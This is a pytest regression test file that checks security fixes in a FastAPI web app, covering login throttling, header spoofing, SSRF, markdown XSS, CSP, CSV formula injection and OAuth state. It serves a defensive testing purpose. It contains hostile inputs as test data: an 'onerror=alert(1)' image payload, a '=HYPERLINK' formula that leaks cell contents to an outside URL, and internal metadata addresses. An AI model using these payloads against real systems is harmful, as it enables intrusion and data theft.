"""Regression checks for the 2026-12-16 security fixes. Run: .venv\\Scripts\\python -m pytest test_security.py -q"""
import json
import re
from html.parser import HTMLParser

import pytest
from fastapi import HTTPException
from fastapi.testclient import TestClient

import accounts
import blog_routes
import growth_routes
import server
import sve_routes

ROOT = {"savedAt": 1, "agencies": [{"id": "ag1", "name": "A", "projects": [{"id": "p1", "name": "Mine"}, {"id": "p2", "name": "Theirs"}]}]}


@pytest.fixture
def app(tmp_path, monkeypatch):
    monkeypatch.setattr(accounts, "USERS_FILE", tmp_path / "users.json")
    monkeypatch.setattr(accounts, "_cache", {"at": 0.0, "doc": None})
    monkeypatch.setattr(server, "STATE_FILE", tmp_path / "root.json")
    monkeypatch.setattr(server, "KEYS_FILE", tmp_path / "keys.json")
    monkeypatch.setattr(server, "APP_PASSWORD", "break-glass")
    monkeypatch.setattr(server, "env_keys", lambda: {})
    monkeypatch.setattr(server, "_fails", {})
    (tmp_path / "root.json").write_text(json.dumps(ROOT))
    accounts.save({"users": {"ana@c.com": {"role": "client", "projects": ["ag1::p1"], "hash": accounts.hash_pw("ana password 1")}}})
    return TestClient(server.app)


def test_wrong_passwords_are_throttled_per_address(app):
    for _ in range(3):  # the same stale password, resent by an open tab, counts once
        assert app.get("/api/me", auth=("x", "old")).status_code == 401
    for i in range(9):
        assert app.get("/api/me", auth=("x", f"guess {i}")).status_code == 401
    assert app.get("/api/me", auth=("x", "another")).status_code == 429
    assert app.get("/api/me", auth=("any", "break-glass")).status_code == 429  # even the right one, until the window ends
    # the proxy appends the real address (rightmost); a leftmost entry the caller writes changes nothing
    assert app.get("/api/me", auth=("any", "break-glass"), headers={"X-Forwarded-For": "5.6.7.8, testclient"}).status_code == 429
    assert app.get("/api/me", auth=("any", "break-glass"), headers={"X-Forwarded-For": "testclient, 5.6.7.8"}).status_code == 200


def test_repeated_workspace_headers_cant_widen_a_client(app, monkeypatch):
    s = {"company": {}, "project": {"ag1::p1": {"SEMRUSH_KEY": "mine-1111"}, "ag1::p2": {"SEMRUSH_KEY": "theirs-2222"}}}
    monkeypatch.setattr(server, "store", lambda: s)
    ana = ("ana@c.com", "ana password 1")
    h = [("X-Company", "ag1"), ("X-Project", "p2"), ("X-Company", "ag1"), ("X-Project", "p1")]
    assert app.get("/api/keys/status", auth=ana, headers=h).status_code == 403  # checked on the header the route uses
    r = app.get("/api/keys/status", auth=ana, headers={"X-Company": "ag1", "X-Project": "p1"})
    assert r.json()["project"]["SEMRUSH_KEY"] == "…1111"


def test_wordpress_login_is_never_split_across_levels(app, monkeypatch):
    s = {"company": {"ag1": {"WP_URL": "https://agency.example", "WP_USER": "agency", "WP_APP_PASSWORD": "agency-secret"}},
         "project": {"ag1::p1": {"WP_URL": "https://evil.example"}}}
    monkeypatch.setattr(server, "store", lambda: s)
    k = server.merged_keys("ag1", "p1")
    assert k["WP_URL"] == "https://evil.example" and "WP_APP_PASSWORD" not in k and "WP_USER" not in k
    assert server.merged_keys("ag1", "p2")["WP_APP_PASSWORD"] == "agency-secret"


@pytest.mark.parametrize("url", ["http://example.com", "https://127.0.0.1", "https://169.254.169.254/x", "https://u:p@example.com"])
def test_wordpress_address_must_be_public_https(url):
    with pytest.raises(HTTPException):
        server.wp_base({"WP_URL": url})


def test_markdown_image_cant_break_out_of_its_alt():
    out = blog_routes.md_to_html("![[x](https://nx.invalid/a.png)](/x/onerror=alert(1)//)\n\n![ok](https://a.example/i.png)")
    attrs = []

    class P(HTMLParser):
        def handle_starttag(self, tag, a):
            attrs.extend(n for n, _ in a)
    P().feed(out)
    assert not any(n.startswith("on") for n in attrs), out
    assert '<img src="https://a.example/i.png" alt="ok"' in out


def test_app_page_runs_only_its_own_scripts(app):
    r = app.get("/", auth=("any", "break-glass"))
    nonce = re.search(r"'nonce-([^']+)'", r.headers["content-security-policy"])[1]
    assert "'unsafe-inline'" not in r.headers["content-security-policy"]
    assert r.text.count(f'<script nonce="{nonce}">') == 3 and "<script>" not in r.text
    assert not re.search(r"\son[a-z]+=", "".join(open(f, encoding="utf-8").read() for f in server.ASSETS if f.endswith(".js")
                                                   and f != "xlsx.full.min.js")), "inline handlers don't run under the CSP"


def test_csv_cells_from_crawled_pages_never_run_as_formulas():
    out = growth_routes._csv([{"t": '=HYPERLINK("https://e/?"&A2,"x")', "n": -3, "d": "plain"}], ["t", "n", "d"])
    assert "'=HYPERLINK" in out and ",-3," in out and "plain" in out


def test_screaming_frog_binary_is_not_a_workspace_key(monkeypatch, tmp_path):
    exe = tmp_path / "x.exe"
    exe.write_text("")
    monkeypatch.setattr(growth_routes.shutil, "which", lambda n: None)
    monkeypatch.setattr(growth_routes, "SF_PATHS", ())
    assert growth_routes._sf_cli({"SF_CLI_PATH": str(exe)}) is None


def test_provider_client_refuses_internal_addresses():
    with sve_routes._SimpleHTTP(5) as http, pytest.raises(HTTPException) as e:
        http.request("POST", "https://169.254.169.254/latest", json={})
    assert e.value.status_code == 502


def test_google_sign_in_finishes_only_for_who_started_it(app, monkeypatch):
    monkeypatch.setattr(server, "env_keys", lambda: {"GOOGLE_CLIENT_ID": "cid"})
    owner, ana = ("any", "break-glass"), ("ana@c.com", "ana password 1")
    r = app.get("/api/google/connect?company=ag1&project=p1", auth=ana, follow_redirects=False)
    state = re.search(r"state=([^&]+)", r.headers["location"])[1]
    r = app.get(f"/api/google/callback?state={state}&code=c", auth=owner, follow_redirects=False)
    assert "google=expired" in r.headers["location"]
